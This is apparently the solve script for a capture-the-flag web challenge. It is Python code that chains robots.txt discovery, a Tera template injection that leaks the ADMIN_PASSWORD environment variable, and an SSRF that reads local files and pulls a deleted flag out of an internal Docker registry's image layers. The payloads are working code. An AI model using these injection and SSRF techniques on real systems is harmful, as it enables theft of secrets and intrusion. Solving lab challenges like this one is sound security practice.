import requests
from urllib.parse import quote_from_bytes
from base64 import b64decode
import tarfile

URL = "http://challenges.brb:8080"


# First step: check /robots.txt
robots = requests.get(f'{URL}/robots.txt').text
# print(robots)

# get the hidden url from it
hidden_url = robots[robots.find("Disallow: ") + len("Disallow: "):]
hidden_info = requests.get(URL + hidden_url).text
# print(hidden_info)
# we get from this call that we search admin:$ADMIN_PASSWORD
# this means that, for the login, we need the user `admin` and the password contained in the env var `ADMIN_PASSWORD`

"""
Discover the SSTI


if we go to a 404 Not Found file, we can see that the URL is displayed in the error page
```
print(requests.get(f'{URL}/just_a_test').text)
```
this will display somewhere 'just_a_test'

then people will have to try things to discover a SSTI, such as
```
print(requests.get(f'{URL}/{quote_from_bytes(b"{{ 7*7 }}")}').text)
```
this should print 49 instead of {{ 7*7 }}, revealing a SSTI

then people will still try and find that the templating engine is named Tera, the Rust templating engine.
by reading the documentation, people will find the `get_env` function
"""
payload = quote_from_bytes(b'{{ get_env(name="ADMIN_PASSWORD") }}')
admin_password_req = requests.get(f'{URL}/{payload}').text
admin_password = admin_password_req[admin_password_req.find("/") + len("/"):]
admin_password = admin_password[:admin_password.find(" ")]
# this has to change depending on the characters in the admin password
# WARNING: `replace("&amp;", "&")` HAS TO BE IN LAST
admin_password = admin_password.replace("&gt;", ">").replace("&amp;", "&")
# print(admin_password)

"""
Discover admin dashboard


once we got the admin password, we need to connect to the admin dashboard
```
s = requests.Session()
print(s.post(f'{URL}/login', data={"username": "admin", "password": admin_password}).text)
```
we look at what happens, and we can see that there is one boat that is in maintenance and has no picture, but an error instead
if we click on the Access button, we can see a detailed error :
`get_url(url="maintenance", headers=["Authorization","Bearer zerodai:lemotdepassedezerodai"]) failed: [6] Could not resolve hostname (Could not resolve host: maintenance)`

this gives us the hint that a function `get_url` exists in the template engine.
hackers should understand this as it follows the same syntax as the `get_env` function they've used before
they will also understand that the `get_url` function uses `curl` as the error message is a curl error
as a note, this is leading to a SSRF vulnerability

by looking at the HTML code, we can see that there is a comment left by the developer to a mysterious Fred that asks us to read the /app/templates/admin.html file

so, with the previous hints and what we know, we have to use again the SSTI, this time with the `get_url` function that we use the same as curl:
```
payload = quote_from_bytes(b'{{ get_url(url="file:///app/templates/admin.html") }}')
print(requests.get(f'{URL}/{payload}').text)
```
here, we find the comment left in the templating format, hence why it wasn't displayed on the HTML page

this comment basically says that we can go to /app/boats.json
```
payload = quote_from_bytes(b'{{ get_url(url="file:///app/boats.json") }}')
print(requests.get(f'{URL}/{payload}').text)
```
we discover a weird `registry_url` field that seem to do nothing
"""

"""
The Docker part


now that we have our SSRF and that we know that weird registry_url, we can go and start the Docker part (finally)
`registry_url` is actually a URL to a Docker registry (aint no way)
so we can try to find some informations, such as the catalog, which is the list of all the images currently on the registry
```
payload = quote_from_bytes(b'{{ get_url(url="http://registry.local/v2/_catalog") }}')
print(requests.get(f'{URL}/{payload}').text)
```
we discover two images : `docksviewer` and `boats`

we can then find with http://registry.local/v2/`image`/tags/list that the two images just have the `latest` tag available
from now on, we will try to get informations from the boats image

the first thing to do is to retrieve the manifest

if hacker's payload looks like
{{ get_url(url="http://registry.local/v2/boats/manifests/latest") }}
to get the manifest, this will send an error that the client does not accept image manifests

he will have to go back to admin dashboard if he has forgotten, that the format is headers=["HeaderName","HeaderValue"]
```
payload = quote_from_bytes(b'{{ get_url(url="http://registry.local/v2/boats/manifests/latest",headers=["Accept","application/vnd.oci.image.manifest.v1+json"]) }}')
print(requests.get(f'{URL}/{payload}').text)
```
this gives us the sha256 of the image config

with this digest, we can get it as it is a blob
```
# change sha256 if it changed by then
payload = quote_from_bytes(b'{{ get_url(url="http://registry.local/v2/boats/blobs/sha256:42128695073d67752726186bd35572b27bb4bf08b2ad978daf0432c4182ddbfc") }}')
print(requests.get(f'{URL}/{payload}').text)
```
here we discover a weird command in .history list : `RUN /bin/sh -c rm /var/www/html/flag.txt`

what we need to do now is just to get the tar archive that correspond to the command `COPY ./html /var/www/html`
to do this, we just have to see where in the list is this command (for me now it is index -2)
and get the blob at the same index in the .rootfs.diff_ids list
"""
# change sha256 if it changed by then
payload = quote_from_bytes(b'{{ get_url(url="http://registry.local/v2/boats/blobs/sha256:26b0a4e8332d414f0ce149fc48d1b09e43bb403a425623f6d50b3141f9698251") }}')
tar_archive_b64 = requests.get(f'{URL}/{payload}').text
# get only the base64 returned, not the whole html page
tar_archive_b64 = tar_archive_b64[tar_archive_b64.find("&#x2F;")+len("&#x2F;"):tar_archive_b64.find("==")+2]
# unescape the escaped /
tar_archive_b64 = tar_archive_b64.replace("&#x2F;", "/")

# write the bytes as a tar file
with open("flag_layer.tar", "wb") as f:
    f.write(b64decode(tar_archive_b64))

# extract the tar file
if tarfile.is_tarfile("flag_layer.tar"):
    with tarfile.open("flag_layer.tar") as f:
        f.extractall(path="./flag")

# read the flag
with open("./flag/var/www/html/flag.txt", "r") as f:
    print(f.read())
